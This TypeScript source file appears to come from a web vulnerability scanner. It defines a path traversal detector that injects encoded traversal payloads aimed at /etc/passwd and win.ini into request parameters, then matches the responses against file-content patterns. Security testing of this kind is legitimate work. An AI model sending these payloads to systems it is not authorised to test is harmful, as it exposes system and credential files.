import type { RequestCoordinator } from '../shared/request-coordinator';
import type { HttpRequest, HttpResponse } from '../shared/types/common';

export interface PathTraversalResult {
  detected: boolean;
  confidence: number;
  payload: string | null;
  evidence: HttpResponse | null;
}

const FILE_PATTERNS: RegExp[] = [
  /root:.*:0:0:.*?:\/(root|home)/, // /etc/passwd
  /\[fonts\]/i, // win.ini
  /\[extensions\]/i, // win.ini
  /for 16-bit app support/i, // win.ini
];

const TRAVERSAL_PAYLOADS = [
  '../../../../etc/passwd',
  '../../../../../etc/passwd',
  '..%2f..%2f..%2f..%2fetc%2fpasswd',
  '....//....//....//etc/passwd',
  '..%5c..%5c..%5c..%5cwindows%5cwin.ini',
  '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
  '/etc/passwd',
  'file:///etc/passwd',
  '..%c0%af..%c0%afetc/passwd',
  '..%252f..%252f..%252fetc%252fpasswd',
];

export class PathTraversalDetector {
  constructor(private coordinator: RequestCoordinator, private agent_id: string) {}

  async detect(base: HttpRequest, param: string, baseline: string): Promise<PathTraversalResult> {
    for (const payload of TRAVERSAL_PAYLOADS) {
      try {
        const resp = await this.send(base, param, payload);
        const match = FILE_PATTERNS.some((p) => p.test(resp.body));
        if (match) {
          return {
            detected: true,
            confidence: 0.98,
            payload,
            evidence: resp,
          };
        }
        // Spring Boot 스타일의 "No such file" 에러도 약한 신호
        if (resp.status === 200 && /Permission denied|Access is denied/i.test(resp.body)) {
          return {
            detected: true,
            confidence: 0.7,
            payload,
            evidence: resp,
          };
        }
      } catch {
        // ignore
      }
    }
    // baseline 은 사용하지 않지만 동작 유도용으로만 남김
    void baseline;
    return { detected: false, confidence: 0, payload: null, evidence: null };
  }

  private async send(base: HttpRequest, param: string, value: string): Promise<HttpResponse> {
    try {
      const url = new URL(base.url);
      if (url.searchParams.has(param) || base.method === 'GET') {
        url.searchParams.set(param, value);
        return this.coordinator.execute(this.agent_id, { ...base, url: url.toString() });
      }
    } catch {
      // fallthrough
    }
    let body = base.body ?? '';
    if (body.trim().startsWith('{')) {
      try {
        const obj = JSON.parse(body) as Record<string, unknown>;
        obj[param] = value;
        body = JSON.stringify(obj);
      } catch {
        // ignore
      }
    } else {
      const p = new URLSearchParams(body);
      p.set(param, value);
      body = p.toString();
    }
    return this.coordinator.execute(this.agent_id, { ...base, body });
  }
}
